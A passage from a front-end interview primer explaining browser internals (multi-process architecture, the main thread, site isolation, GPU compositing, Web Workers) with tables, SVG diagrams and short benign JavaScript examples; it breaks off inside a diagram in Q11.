---
type: interview-prep
---

# Front End Interview Primer — 333 Questions

Comprehensive Q+A primer for front-end interviews, focused on **how the browser works and how to build fast, correct web front ends** — the engineering, not the visual styling. A System Fundamentals companion covering browser internals (rendering path, JS engine, event loop), cookies/storage/security, the network, and web performance (loading, runtime, Core Web Vitals). Framework-agnostic: concepts illustrated with vanilla JS, cross-referencing the Security, Networking, Concurrency, and Testing primers rather than duplicating them.

Each answer is interview-shaped: opinionated, concrete, with real JS/HTML/HTTP code, ASCII/rendering-pipeline diagrams, and comparison tables (localStorage vs sessionStorage vs cookies vs IndexedDB, reflow vs repaint vs composite, CSR vs SSR vs SSG vs ISR, HTTP/1.1 vs 2 vs 3, macro- vs microtasks). Warm-up ("what's the DOM", "cookie vs localStorage", "what is the event loop") to senior ("walk the critical rendering path", "explain hydration and its cost", "diagnose a janky scroll", "why does this closure leak memory", "how do you cut LCP/INP").

1. [[#Front-End Fundamentals & the Browser]]
2. [[#HTML & the DOM]]
3. [[#The Critical Rendering Path]]
4. [[#The JavaScript Engine]]
5. [[#The Event Loop & Async JS]]
6. [[#JavaScript Language Internals]]
7. [[#The DOM Event Model]]
8. [[#Cookies, Sessions & Web Storage]]
9. [[#Browser Security Model]]
10. [[#HTTP & Networking from the Browser]]
11. [[#Browser Caching]]
12. [[#Web Performance — Loading]]
13. [[#Web Performance — Runtime & Rendering]]
14. [[#Core Web Vitals & Measurement]]
15. [[#Rendering Strategies]]
16. [[#State & Data Fetching]]
17. [[#Web APIs & Browser Capabilities]]
18. [[#Accessibility & Semantics]]
19. [[#Front-End Architecture & Build Tooling]]
20. [[#Front-End Testing & Debugging]]
21. [[#Front-End Scenario & Interview Playbooks]]

## Front-End Fundamentals & the Browser

### Summary

**What this topic covers**

The machine your code actually runs on. Before a single line of a framework matters, there is a **browser** — a large, multi-process C++ application that turns a URL into pixels, and turns clicks into events your JavaScript can see. This topic covers what a browser *is* (a multi-process system: browser process, one or more renderer processes, GPU process, network/utility processes), what lives inside a renderer (a **rendering engine** like Blink/WebKit/Gecko *plus* a **JS engine** like V8/JSC/SpiderMonkey), and the single most important operational fact for a front-end engineer: **almost everything you write runs on one thread — the main thread — and that thread also does layout and paint.** The 16 questions here frame the whole primer. Get the mental model of "URL to pixels" and "one busy main thread" right, and every later topic (the critical rendering path, the event loop, web performance, hydration) is just detail filled into this skeleton.

**Mental model**

Picture the browser as an operating system for the web, not a document viewer. A single tab is not one program — it is several OS processes cooperating. The **browser process** owns the chrome (address bar, tabs), coordinates everything, and is the only one allowed to talk to the disk and network directly. Each site gets a sandboxed **renderer process** that parses HTML/CSS, runs your JS, and computes the page — but it cannot touch the OS; it asks the browser process for everything. A shared **GPU process** rasterizes and composites pixels. Inside a renderer, two engines share the same main thread: the **rendering engine** (builds the DOM/CSSOM, does layout and paint) and the **JS engine** (parses and executes your JavaScript). Because they share the thread, your slow `for` loop literally blocks the page from painting. The senior instinct that flows from this: "what is the main thread doing right now, and how do I keep it free?" Everything fast on the web is about *not* blocking that thread — offloading to compositor threads, workers, the GPU, or the network.

```svg
<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 400 330" role="img" aria-label="A sandboxed renderer process asks the browser process for disk and network; its main thread is shared by the JS engine and the rendering engine; the GPU process composites" font-family="system-ui,-apple-system,'Segoe UI',Roboto,sans-serif">
  <text fill="currentColor" font-size="12.5" font-weight="600" x="200" y="15" text-anchor="middle">One tab, several processes</text>
  <rect fill="currentColor" fill-opacity=".12" stroke="currentColor" stroke-opacity=".55" stroke-width="1.2" x="10" y="42" width="380" height="42" rx="8"/>
  <text fill="currentColor" font-size="12.5" font-weight="600" x="200" y="59.6" text-anchor="middle">Browser process</text>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="200" y="74.6" text-anchor="middle">address bar, tabs, disk, network</text>
  <rect fill="currentColor" fill-opacity=".06" stroke="currentColor" stroke-opacity=".45" stroke-width="1.3" x="10" y="124" width="262" height="162" rx="8"/>
  <text fill="currentColor" font-size="12.5" font-weight="600" x="141" y="142" text-anchor="middle">Renderer process, sandboxed</text>
  <polyline stroke="currentColor" stroke-opacity=".8" stroke-width="1.8" fill="none" points="60,122 60,94"/>
  <path fill="currentColor" fill-opacity=".8" d="M60,86L64.5,94L55.5,94Z"/>
  <polyline stroke="currentColor" stroke-opacity=".8" stroke-width="1.8" fill="none" points="80,86 80,114"/>
  <path fill="currentColor" fill-opacity=".8" d="M80,122L75.5,114L84.5,114Z"/>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="92" y="108" text-anchor="start">IPC: it must ask for everything</text>
  <rect fill="var(--accent)" fill-opacity=".25" stroke="var(--accent)" stroke-width="1.4" x="20" y="152" width="242" height="78" rx="8"/>
  <text fill="var(--accent)" font-size="12.5" font-weight="600" x="141" y="169" text-anchor="middle">Main thread: one job at a time</text>
  <rect fill="currentColor" fill-opacity=".06" stroke="currentColor" stroke-opacity=".45" stroke-width="1.3" x="28" y="177" width="110" height="45" rx="8"/>
  <text fill="currentColor" font-size="12.5" font-weight="600" x="83" y="196.1" text-anchor="middle">JS engine</text>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="83" y="211.1" text-anchor="middle">your code</text>
  <rect fill="currentColor" fill-opacity=".06" stroke="currentColor" stroke-opacity=".45" stroke-width="1.3" x="144" y="177" width="110" height="45" rx="8"/>
  <text fill="currentColor" font-size="12.5" font-weight="600" x="199" y="196.1" text-anchor="middle">Rendering</text>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="199" y="211.1" text-anchor="middle">layout, paint</text>
  <rect fill="currentColor" fill-opacity=".06" stroke="currentColor" stroke-opacity=".45" stroke-width="1.3" x="20" y="238" width="242" height="40" rx="8"/>
  <text fill="currentColor" font-size="12.5" font-weight="600" x="141" y="254.6" text-anchor="middle">Compositor thread</text>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="141" y="269.6" text-anchor="middle">scroll, transform, opacity</text>
  <rect fill="currentColor" fill-opacity=".06" stroke="currentColor" stroke-opacity=".45" stroke-width="1.3" x="306" y="186" width="84" height="72" rx="8"/>
  <text fill="currentColor" font-size="12.5" font-weight="600" x="348" y="203.6" text-anchor="middle">GPU</text>
  <text fill="currentColor" font-size="12.5" font-weight="600" x="348" y="218.6" text-anchor="middle">process</text>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="348" y="233.6" text-anchor="middle">composites</text>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="348" y="248.6" text-anchor="middle">pixels</text>
  <polyline stroke="var(--accent)" stroke-width="2.4" fill="none" points="272,222 296,222"/>
  <path fill="var(--accent)" d="M304,222L296,226.5L296,217.5Z"/>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="200" y="304" text-anchor="middle">Both engines share that thread, so a slow loop</text>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="200" y="319" text-anchor="middle">in your code also stops the page painting.</text>
</svg>
```

**Key terms**

- **Browser process** — the privileged coordinator; owns UI, disk, network, and spawns/sandboxes the others.
- **Renderer process** — sandboxed, one per site (roughly); parses content, runs JS, computes the page. Where you live.
- **GPU process** — shared; rasterizes tiles and composites layers into the final image on screen.
- **Rendering engine** — Blink (Chrome/Edge), WebKit (Safari), Gecko (Firefox); builds DOM+CSSOM, does layout and paint.
- **JS engine** — V8 (Chrome/Node), JavaScriptCore (Safari), SpiderMonkey (Firefox); parses and executes JS.
- **Main thread** — the one thread per renderer that runs JS, style, layout, and paint. The bottleneck.
- **Compositor thread** — separate renderer thread that can scroll and animate transforms/opacity *without* the main thread.
- **Site isolation** — putting each origin in its own process so a compromised page can't read another's memory (Spectre-era defence).
- **Sandbox** — the OS-level jail a renderer runs in; no direct file/network access, must ask the browser process.
- **IPC** — inter-process communication; how renderer, browser, and GPU processes message each other.

**Why interviewers ask this**

This separates people who "use React" from engineers who understand the platform. A junior answer to "what happens when you type a URL?" stops at "it makes a request and shows the page." A senior answer names DNS, TLS, the response streaming into a renderer process, the parser building the DOM, CSS blocking render, JS potentially blocking parsing, and the compositor putting pixels on the GPU — and knows *which of those is on the critical path*. Interviewers use browser-internals questions as a proxy for whether you can debug performance and correctness problems that the framework can't hide: why a page is janky, why first paint is slow, why an animation drops frames. Knowing there is a main thread — and that it is precious — is the single highest-leverage fact in front-end engineering.

**Common confusions**

- "The browser is single-threaded" — no; the *browser* is many processes and many threads. It's your *JavaScript* (per renderer) that is effectively single-threaded on the main thread.
- "Renderer = the thing that draws" — the renderer process does parsing, JS, style, layout *and* paint; drawing to screen is finished by the GPU process compositing.
- "Chrome is V8" — V8 is only the JS engine. The rendering engine (Blink) is separate and far larger; it owns the DOM, CSS, layout, and paint.
- "Each tab is one process" — closer to "each *site* is one process" (site isolation); one tab can host several renderer processes (iframes from other origins).
- "The GPU does the layout" — no; layout and paint-order are computed on the CPU/main thread; the GPU rasterizes and composites the resulting layers.

**What follows from this topic**

Everything. "URL to pixels" expands into **The Critical Rendering Path** (DOM→CSSOM→render tree→layout→paint→composite). "One busy main thread" expands into the **event loop** and **web performance — runtime** (long tasks, jank, INP). "The DOM the parser builds" is the next topic, **HTML & the DOM**. The JS engine mentioned here gets its own deep dive (V8, hidden classes, JIT, GC). Keep returning to the two anchors — *multi-process browser, single main thread per renderer* — and the rest of the primer coheres.

### Q1. What actually happens when you type a URL and press Enter — from URL to pixels?

At a high level, roughly these stages. It's the canonical front-end interview opener; know the shape and which parts block.

```
URL → DNS lookup → TCP + TLS handshake → HTTP request
    → server responds with HTML → browser starts parsing
    → HTML → DOM tree   (bytes streamed in)
    → CSS  → CSSOM      (render-blocking)
    → DOM + CSSOM → render tree → layout → paint → composite → PIXELS
    → JS runs (can block parsing), event loop takes over for interactivity
```

Key beats to mention:
- **Navigation** happens in the browser process; it hands the response to a **renderer process**.
- The parser builds the **DOM incrementally** as bytes arrive — the browser doesn't wait for the whole file.
- **CSS is render-blocking**; a synchronous `<script>` is **parser-blocking**.
- Pixels are produced by **layout → paint → composite**, the last step on the GPU.

Depth signal: say *which* steps you'd optimize (TLS/preconnect, TTFB, render-blocking CSS/JS) rather than just listing them. This whole flow is unpacked in the Critical Rendering Path topic; the network legs cross-reference the Networking primer (DNS/TCP/TLS).

### Q2. Describe the browser's multi-process architecture. Why isn't it one process?

Modern browsers split work across processes:

| Process | Responsibility | Privilege |
|---|---|---|
| Browser | UI/chrome, tabs, coordination, disk + network | High (unsandboxed) |
| Renderer | Parse HTML/CSS, run JS, layout, paint — per site | Low (sandboxed) |
| GPU | Rasterize + composite layers to screen | Medium |
| Network/Utility | Fetching, decoding, out-of-process services | Low |

Three reasons it's not one process:
- **Stability** — a crash in one renderer kills one tab, not the browser.
- **Security** — renderers run untrusted web content in a **sandbox** with no direct OS access; **site isolation** puts each site in its own process so a Spectre-style side-channel can't read another site's data.
- **Performance** — work parallelizes across CPU cores; the GPU process centralizes graphics.

The cost is **IPC** overhead and higher memory use (each process has its own heap and V8 instance) — the tradeoff browsers accept for isolation.

### Q3. What's inside a renderer process? Distinguish the rendering engine from the JS engine.

A renderer bundles two distinct engines that share the main thread:

- **Rendering engine** (Blink in Chrome/Edge, WebKit in Safari, Gecko in Firefox) — owns the DOM, CSS parsing, the CSSOM, style resolution, **layout**, and **paint**. This is the bulk of the browser.
- **JS engine** (V8 in Chrome, JavaScriptCore in Safari, SpiderMonkey in Firefox) — parses and executes JavaScript, manages the JS heap and garbage collection.

```svg
<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 400 246" role="img" aria-label="The rendering engine and the JS engine sit side by side in a renderer process and both run on its main thread" font-family="system-ui,-apple-system,'Segoe UI',Roboto,sans-serif">
  <text x="200" y="15" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">Two engines, one main thread</text>
  <rect x="10" y="28" width="380" height="176" rx="6" fill="currentColor" fill-opacity="0.12" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="200" y="45" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">Renderer process</text>
  <rect x="22" y="56" width="136" height="88" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="90" y="74" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">Rendering engine</text>
  <text x="90" y="92" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">DOM, CSSOM, style,</text>
  <text x="90" y="108" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">layout, paint</text>
  <text x="90" y="132" text-anchor="middle" font-size="11" fill="currentColor" fill-opacity=".85">Blink, WebKit, Gecko</text>
  <rect x="242" y="56" width="136" height="88" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="310" y="74" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">JS engine</text>
  <text x="310" y="92" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">runs JavaScript,</text>
  <text x="310" y="108" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">JS heap and GC</text>
  <text x="310" y="132" text-anchor="middle" font-size="11" fill="currentColor" fill-opacity=".85">V8, JSC, SpiderMonkey</text>
  <polyline fill="none" stroke="currentColor" stroke-opacity=".75" stroke-width="1.6" points="242.0,88.0 165.0,88.0"/>
  <path d="M158.0,88.0L165.0,84.0L165.0,92.0Z" fill="currentColor" fill-opacity=".75"/>
  <text x="200" y="81" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">DOM calls</text>
  <polyline fill="none" stroke="currentColor" stroke-opacity=".75" stroke-width="1.6" points="158.0,118.0 235.0,118.0"/>
  <path d="M242.0,118.0L235.0,122.0L235.0,114.0Z" fill="currentColor" fill-opacity=".75"/>
  <text x="200" y="111" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">events</text>
  <rect x="22" y="166" width="356" height="28" rx="6" fill="var(--accent)" fill-opacity="0.25" stroke="var(--accent)" stroke-width="1.5"/>
  <text x="200.0" y="184.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">one main thread</text>
  <polyline fill="none" stroke="currentColor" stroke-opacity=".75" stroke-width="1.6" points="90.0,144.0 90.0,159.0"/>
  <path d="M90.0,166.0L86.0,159.0L94.0,159.0Z" fill="currentColor" fill-opacity=".75"/>
  <polyline fill="none" stroke="currentColor" stroke-opacity=".75" stroke-width="1.6" points="310.0,144.0 310.0,159.0"/>
  <path d="M310.0,166.0L306.0,159.0L314.0,159.0Z" fill="currentColor" fill-opacity=".75"/>
  <text x="200" y="221" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">A long JS task blocks style and layout.</text>
  <text x="200" y="238" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">A huge layout blocks JS.</text>
</svg>
```

They are separate components but cooperate constantly: your JS calls `document.createElement` (rendering engine's DOM API), the rendering engine dispatches a `click` event that runs your JS handler. Crucially, **both run on the same main thread** — so a long-running JS task blocks style and layout, and a huge layout blocks JS. Node.js reuses V8 *without* Blink, which is exactly why there's no `document` in Node: the JS engine and rendering engine are independent.

### Q4. What is the main thread and why do front-end engineers obsess over it?

The **main thread** is the single thread in a renderer process that runs, in an interleaved loop: **JavaScript execution, style calculation, layout, paint recording, and event handling.** Because it's one thread, these compete. If your JS runs for 200ms, the browser cannot process clicks, cannot run layout, cannot paint — the page is frozen for 200ms.

This is *the* front-end performance principle. A frame budget at 60fps is **~16.6ms**; anything on the main thread eating into that drops frames ("jank"). Any single task over **50ms** is a "long task" and hurts responsiveness (it's what **INP** measures). So the entire craft of front-end performance reduces to: *keep the main thread free.* You do that by moving work to **Web Workers** (CPU off-thread), the **compositor thread** (scroll/transform/opacity animations), the **GPU** (compositing), or the **network/service worker** — or by simply doing less work and breaking long tasks into chunks.

### Q5. If JS is "single-threaded," how does the browser do so many things at once?

"Single-threaded" describes **your JavaScript**, not the browser. Your JS runs on one main thread per renderer, one task at a time, via the **event loop**. But the browser is deeply multi-threaded *around* your code:

- **Networking** happens off-thread (network process) — `fetch` doesn't block.
- **Compositing and scrolling** run on the **compositor thread** — a page can scroll smoothly even while the main thread is busy (as long as you didn't force main-thread scroll with a non-passive listener).
- **Rasterization** runs on raster threads / the GPU process.
- **Web Workers** give you *additional* JS threads with no DOM access, communicating via `postMessage`.

```svg
<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 400 252" role="img" aria-label="Your JavaScript runs on the main thread while other browser threads do networking, compositing, raster and worker code" font-family="system-ui,-apple-system,'Segoe UI',Roboto,sans-serif">
  <text x="200" y="15" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">One JS thread, many threads around it</text>
  <rect x="12" y="82" width="118" height="76" rx="6" fill="var(--accent)" fill-opacity="0.25" stroke="var(--accent)" stroke-width="1.5"/>
  <text x="71" y="108" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">Main thread</text>
  <text x="71" y="126" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">your JS,</text>
  <text x="71" y="142" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">one task at a time</text>
  <rect x="196" y="30" width="192" height="40" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="292" y="47" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">Network process</text>
  <text x="292" y="63" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">fetch does not block</text>
  <polyline fill="none" stroke="currentColor" stroke-opacity=".75" stroke-width="1.6" points="163.0,50.0 189.0,50.0"/>
  <path d="M196.0,50.0L189.0,54.0L189.0,46.0Z" fill="currentColor" fill-opacity=".75"/>
  <rect x="196" y="76" width="192" height="40" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="292" y="93" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">Compositor thread</text>
  <text x="292" y="109" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">scrolling, moving layers</text>
  <polyline fill="none" stroke="currentColor" stroke-opacity=".75" stroke-width="1.6" points="163.0,96.0 189.0,96.0"/>
  <path d="M196.0,96.0L189.0,100.0L189.0,92.0Z" fill="currentColor" fill-opacity=".75"/>
  <rect x="196" y="122" width="192" height="40" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="292" y="139" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">Raster threads, GPU</text>
  <text x="292" y="155" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">layers into pixels</text>
  <polyline fill="none" stroke="currentColor" stroke-opacity=".75" stroke-width="1.6" points="163.0,142.0 189.0,142.0"/>
  <path d="M196.0,142.0L189.0,146.0L189.0,138.0Z" fill="currentColor" fill-opacity=".75"/>
  <rect x="196" y="168" width="192" height="40" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="292" y="185" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">Web Workers</text>
  <text x="292" y="201" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">more JS, no DOM access</text>
  <polyline fill="none" stroke="currentColor" stroke-opacity=".75" stroke-width="1.6" points="163.0,188.0 189.0,188.0"/>
  <path d="M196.0,188.0L189.0,192.0L189.0,184.0Z" fill="currentColor" fill-opacity=".75"/>
  <polyline fill="none" stroke="currentColor" stroke-opacity=".75" stroke-width="1.6" points="163.0,50.0 163.0,188.0"/>
  <polyline fill="none" stroke="currentColor" stroke-opacity=".75" stroke-width="1.6" points="130.0,120.0 163.0,120.0"/>
  <text x="200" y="227" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">Only the thread that touches the DOM is serialized.</text>
  <text x="200" y="244" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">The rest of the browser carries on around it.</text>
</svg>
```

So concurrency is real; it's the *DOM-touching, app-logic* thread that's serialized. The mental model: your JS is a single cashier, but there's a whole warehouse of threads behind them. The event loop is how the cashier picks the next customer — covered in its own topic.

### Q6. What does a front-end engineer actually need to understand *beneath* the framework?

React/Vue/Svelte are abstractions over three browser realities they cannot hide:

1. **The DOM and the rendering pipeline** — frameworks ultimately produce DOM mutations that trigger layout and paint. If you don't know reflow vs repaint vs composite, you can't explain why a component is janky.
2. **The event loop and the single main thread** — hooks, effects, and state updates are scheduled onto tasks and microtasks. Hydration, `startTransition`, and "why is my input laggy" all live here.
3. **The network and caching** — data fetching, waterfalls, cache headers, and bundle loading are browser/HTTP concerns the framework merely wraps.

The honest framing for an interview: frameworks manage *when and what* to mutate in the DOM; the browser decides *how expensive* that mutation is. Senior engineers debug at the browser layer when the framework's abstraction leaks — and it always eventually leaks under performance pressure.

### Q7. Compare the major browser engines. Why does it matter which one a user has?

| Browser | Rendering engine | JS engine |
|---|---|---|
| Chrome / Edge / Brave | Blink | V8 |
| Safari (+ all iOS browsers) | WebKit | JavaScriptCore |
| Firefox | Gecko | SpiderMonkey |

Why it matters:
- **iOS**: every browser on iOS — including "Chrome" and "Firefox" — is required to use **WebKit** under the hood. So Safari's engine behaviour is unavoidable for iOS users; you test against WebKit whether you like it or not.
- **Feature and bug divergence**: new APIs ship on different timelines; layout and CSS edge cases differ. This is why you feature-detect (`if ('IntersectionObserver' in window)`) rather than sniff user agents.
- **Performance characteristics** differ (GC behaviour, JIT tiers), though rarely enough to change architecture.

The practical takeaway: build to standards, feature-detect, and test on at least Blink + WebKit.

### Q8. What is site isolation and what security problem does it solve?

**Site isolation** puts pages from different sites into different renderer **processes**, even when one is embedded in another (a cross-origin iframe gets its own process). The problem it solves is **memory disclosure via side channels** — specifically Spectre/Meltdown-class attacks, where speculative execution lets code read memory it shouldn't within the same process. Before site isolation, an evil ad in an iframe shared the victim page's renderer memory and could potentially read its data.

```svg
<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 400 254" role="img" aria-label="Without isolation an evil iframe shares the page's process memory, with isolation it has a process of its own" font-family="system-ui,-apple-system,'Segoe UI',Roboto,sans-serif">
  <text x="200" y="15" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">Site isolation: a process per site</text>
  <text x="100" y="40" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">Before</text>
  <text x="300" y="40" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">With site isolation</text>
  <rect x="12" y="50" width="176" height="150" rx="6" fill="currentColor" fill-opacity="0.12" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="100" y="68" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">one renderer process</text>
  <rect x="32" y="78" width="136" height="34" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="100.0" y="99.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">victim page</text>
  <rect x="32" y="154" width="136" height="34" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="100.0" y="175.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">evil iframe</text>
  <polyline fill="none" stroke="var(--accent)" stroke-width="2.2" points="100.0,154.0 100.0,119.0"/>
  <path d="M100.0,112.0L104.0,119.0L96.0,119.0Z" fill="var(--accent)"/>
  <text x="108" y="137" text-anchor="start" font-size="11.5" fill="var(--accent)">could read</text>
  <rect x="212" y="50" width="176" height="66" rx="6" fill="currentColor" fill-opacity="0.12" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="300" y="68" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">renderer process 1</text>
  <rect x="232" y="76" width="136" height="32" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="300.0" y="96.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">victim page</text>
  <rect x="212" y="134" width="176" height="66" rx="6" fill="currentColor" fill-opacity="0.12" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="300" y="152" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">renderer process 2</text>
  <rect x="232" y="160" width="136" height="32" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="300.0" y="180.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">evil iframe</text>
  <polyline fill="none" stroke="var(--accent)" stroke-width="2.2" stroke-dasharray="5 4" points="204.0,125.0 396.0,125.0"/>
  <text x="200" y="229" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">A Spectre-style attack reads memory in its own process.</text>
  <text x="200" y="246" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">The victim's data is no longer in that address space.</text>
</svg>
```

By enforcing a process boundary per site, the OS memory protection between processes becomes a real security boundary: attacker code simply isn't in the same address space as victim data. It's the browser-side complement to the **same-origin policy** (which is a *logical* boundary within a page) — cross-reference the Browser Security topic and the Security primer. The cost is memory: more processes, more V8 heaps.

### Q9. Where does the GPU fit in? What runs on it vs the CPU?

The **CPU / main thread** computes *what* the page looks like: it builds the DOM/CSSOM, resolves styles, runs **layout** (geometry) and **paint** (records draw commands per layer). The **GPU** (via the GPU process) does **rasterization** (turning those draw commands into actual pixels for tiles) and **compositing** (stacking the layers, applying transforms/opacity, and drawing the final frame to the screen).

The performance lever this exposes: animations of **`transform` and `opacity`** can be handled almost entirely by the compositor + GPU, *bypassing layout and paint on the main thread* — which is why they stay smooth even under main-thread load. Animating `top`/`left`/`width` instead forces main-thread layout+paint every frame and janks. "Promote to a compositor layer" (e.g. `will-change: transform`) is a GPU-offload technique. Detail lives in the Critical Rendering Path and runtime-performance topics.

### Q10. Why can a heavy JavaScript task freeze the entire page, including scrolling and clicks?

Because JS, event dispatch, style, layout, and paint all share **one main thread**. While a synchronous JS task runs, the event loop cannot pick up the next task — so queued `click`s, `input`s, timers, and *rendering steps* all wait. The page is literally unresponsive until the task returns.

```javascript
// This freezes the tab for the whole loop — no clicks, no paint, no scroll-into-JS
button.addEventListener('click', () => {
  const start = Date.now();
  while (Date.now() - start < 3000) {} // 3s of blocked main thread
});
```

Nuance: *compositor-driven* scrolling can still work if you used passive listeners and only animate transform/opacity — but anything requiring the main thread (React re-render, non-passive scroll handler, layout) is stuck. The fixes: break work into chunks (yield to the event loop), move CPU work to a **Web Worker**, or defer non-urgent work. This is the concrete face of "keep the main thread free."

### Q11. What is a Web Worker and when does it earn its keep?

A **Web Worker** is a separate JS thread in the renderer with **no DOM access** and no shared memory by default — it communicates with the main thread via `postMessage` (structured-clone copied data) or a `SharedArrayBuffer` for shared memory.

```javascript
// main.js
const worker = new Worker('crunch.js');
worker.postMessage(bigDataset);
worker.onmessage = (e) => render(e.data); // result comes back, main thread stayed free
// crunch.js
onmessage = (e) => postMessage(expensiveProcess(e.data));
```

```svg
<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 400 226" role="img" aria-label="The main thread posts data to a worker, stays responsive while the worker computes, then renders the result" font-family="system-ui,-apple-system,'Segoe UI',Roboto,sans-serif">
  <text x="200" y="15" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">A Web Worker keeps the main thread free</text>
  <text x="10" y="73.0" text-anchor="start" font-size="11.5" font-weight="600" fill="currentColor">Main</text>
  <text x="10" y="153.0" text-anchor="start" font-size="11.5" font-weight="600" fill="currentColor">Worker</text>
  <rect x="64" y="56" width="48" height="26" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="88.0" y="73.2" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">send</text>
  <rect x="116" y="56" width="190" height="26" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="211.0" y="73.2" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">free: clicks, paint, input</text>
  <rect x="310" y="56" width="78" height="26" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="349.0" y="73.2" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">render</text>
  <rect x="126" y="136" width="170" height="26" rx="6" fill="var(--accent)" fill-opacity="0.25" stroke="var(--accent)" stroke-width="1.5"/>
  <text x="211.0" y="153.2" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">expensive work</text>
  <polyline fill="none" stroke="currentColor" stroke-opacity=".75" stroke-width="1.6" points="88.0,82.0 88.0,149.0 119.0,149.0"/>
  <path d="M126.0,149.0L119.0,153.0L119.0,145.0Z" fill="currentColor" fill-opacity=".75"/>
  <polyline fill="none" stroke="currentColor" stroke-opacity=".75" stroke-width="1.6" points="296.0,149.0 349.0,149.0 349.0,89.0"/>
  <path d="M349.0,82.0L353.0,89.0L345.0,89.0Z" fill="currentColor" fill-opacity=".75"/>
  <text x="96" y="113" text-anchor="start" font-size="11.5" fill="currentColor" fill-opacity=".85">postMessage(data)</text>
  <text x="341" y="113" text-anchor="end" font-size="11.5" fill="currentColor" fill-opacity=".85">postMessage(result)</text>
  <text x="200" y="201" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">The data is copied by default. The worker has no DOM.</text>
